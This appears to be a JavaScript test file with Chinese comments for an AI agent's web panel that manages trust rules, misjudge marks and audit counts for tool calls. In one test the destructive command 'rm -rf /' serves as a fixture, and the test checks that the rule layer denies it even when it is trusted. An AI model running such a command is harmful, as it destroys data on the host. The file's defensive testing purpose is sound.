  const prefix = fixture.config.webpanel.routePrefix
  const sha = 'a'.repeat(64)

  const first = await fixture.call(`${prefix}/api/action`, {
    method: 'POST',
    body: { action: 'trust', tool: 'bash', argsSha: sha },
  })
  assert.equal(first.res.status, 200)
  const duplicate = await fixture.call(`${prefix}/api/action`, {
    method: 'POST',
    body: { action: 'trust', tool: 'bash', argsSha: sha },
  })
  assert.equal(duplicate.res.status, 409, '重复信任必须 409')

  const short = await fixture.call(`${prefix}/api/action`, {
    method: 'POST',
    body: { action: 'trust', tool: 'bash', argsSha: sha.slice(0, 16) },
  })
  assert.equal(short.res.status, 400, '16 位摘要不得用于信任匹配')

  // 旧审计行（无 argsShaFull）：带 date/sid/i 发起信任 → 409
  const legacy = await fixture.call(`${prefix}/api/action`, {
    method: 'POST',
    body: { action: 'trust', tool: 'bash', argsSha: sha, date: fixture.date, sid: 's-alpha', i: 0 },
  })
  assert.equal(legacy.res.status, 409)

  const cleared = await fixture.call(`${prefix}/api/action`, {
    method: 'POST',
    body: { action: 'trust', tool: 'bash', argsSha: sha, clear: true },
  })
  assert.equal(cleared.res.status, 200)
  assert.equal((await fixture.store.snapshot()).trust.size, 0)
})

test('WP-A6 误判标记：mark 落账、重复标记去重、无标记取消 409', async () => {
  const fixture = createFixture({ bySession: fixtureEntries() })
  const prefix = fixture.config.webpanel.routePrefix
  const body = { action: 'mark-misjudge', date: fixture.date, sid: 's-alpha', i: 0 }

  const first = await fixture.call(`${prefix}/api/action`, { method: 'POST', body })
  assert.equal(first.res.status, 200)
  assert.equal(bodyJson(first.res).data.result.misjudge, true)
  const duplicate = await fixture.call(`${prefix}/api/action`, { method: 'POST', body })
  assert.equal(duplicate.res.status, 200)
  assert.equal(bodyJson(duplicate.res).data.result.deduped, true)
  assert.equal((await fixture.store.snapshot()).marks.size, 1)

  // entry 详情应带 misjudge 标记
  const detail = await fixture.call(`${prefix}/api/entry?date=${fixture.date}&sid=s-alpha&i=0`)
  assert.equal(detail.json.data.entry.marks.misjudge, true)

  const noMark = await fixture.call(`${prefix}/api/action`, {
    method: 'POST',
    body: { action: 'mark-misjudge', date: fixture.date, sid: 's-alpha', i: 5, clear: true },
  })
  assert.equal(noMark.res.status, 409)
})

test('WP-A6 规则层 deny 优先：信任规则不能覆盖规则拒绝，只对已放行的调用生效', async () => {
  const dir = freshDir()
  const root = 'rm -rf /'
  const plain = 'node app.mjs'
  const shaRoot = hashArgsFull({ command: root })
  const shaPlain = hashArgsFull({ command: plain })
  fs.writeFileSync(path.join(dir, 'panel.jsonl'), [
    JSON.stringify({ v: 1, ts: '2026-12-15T00:00:00.000Z', actor: 'panel', action: 'trust', target: { tool: 'bash', argsSha: shaRoot } }),
    JSON.stringify({ v: 1, ts: '2026-12-15T00:00:01.000Z', actor: 'panel', action: 'trust', target: { tool: 'bash', argsSha: shaPlain } }),
    '',
  ].join('\n'), 'utf8')

  const session = fixtureSession()
  const ctx = makeCtx({
    session,
    approval: makeApproval(),
    llm: makeLlm([]),
    commands: makeCommands(),
    services: { webServer: { host: '127.0.0.1', port: 1772, register: () => () => {} } },
  })
  apply(ctx, applyConfig(dir, {
    webpanel: {
      enabled: true,
      tokenFile: path.join(dir, 'panel.token'),
      actionLog: path.join(dir, 'panel.jsonl'),
      trust: { enabled: true },
    },
  }))

  const denied = await ctx.emitPreExecute({ agent: { session }, name: 'bash', arguments: { command: root } })
  assert.equal(denied.kind, 'deny', '规则层拒绝必须先于信任规则')

  const allowed = await ctx.emitPreExecute({ agent: { session }, name: 'bash', arguments: { command: plain } })
  assert.equal(allowed.kind, 'allow')
  // 命中信任规则必须写审计（ruleId=panel-trust）；审计异步落盘，用统一的轮询 helper 等
  const trustRow = await waitForAuditRow(dir, null, (row) => row.ruleId === 'panel-trust')
  assert.ok(trustRow !== undefined, '命中信任规则应写审计（ruleId=panel-trust）')
  assert.equal(trustRow.source, 'trust')
  assert.equal(trustRow.decision, 'allow')
})

// 供 smoke 脚本复用的夹具（避免两边数据漂移）
export { fixtureEntries, setupPanel, localDate, writeAuditDay }

// —— v0.9.8：首屏只算计数、索引落盘后重启也快 ——

test('v0.9.8 计数索引：summary 落盘 .panel-counts.json，重启后同目录命中索引（cache=warm）', async () => {
  const fixture = startPanel({ bySession: fixtureEntries() })
  const first = await fixture.request(`${fixture.prefix}/api/summary?date=${fixture.date}`)
  assert.equal(first.res.status, 200)
  const total = first.json.data.total

  // 索引写入是合并写（200ms 节流）
  await new Promise((resolve) => setTimeout(resolve, 400))
  const indexPath = path.join(fixture.dir, '.panel-counts.json')
  assert.ok(fs.existsSync(indexPath), '应写出计数索引')
  const index = JSON.parse(fs.readFileSync(indexPath, 'utf8'))
  assert.equal(index.version, 1)
  assert.ok(index.days[fixture.date] !== undefined, '索引应含当天')
  assert.equal(index.days[fixture.date].total, total)

  // 新进程等价物：同一日志目录新建面板实例（此刻 dayCache 为空，只能靠索引）
  const { createApi } = await import('../dist/webpanel/api.js')
  const { createAuditLog } = await import('../dist/audit/log.js')
  const reopened = createApi({
    config: fixture.config,
    logger: makeLogger(),
    log: createAuditLog({ dir: fixture.dir }),
  })
  const again = await reopened.summary(new URLSearchParams(`date=${fixture.date}`))
  assert.equal(again.error, undefined)
  assert.equal(again.data.total, total, '趋势/总数应与首次一致')
  // 当天明细仍需解析（这天只有一份日志）；趋势的 30 天计数来自索引，结果必须与首次逐日一致。
  assert.deepEqual(again.data.dates, first.json.data.dates, '重启后趋势逐日计数应与索引一致')
})
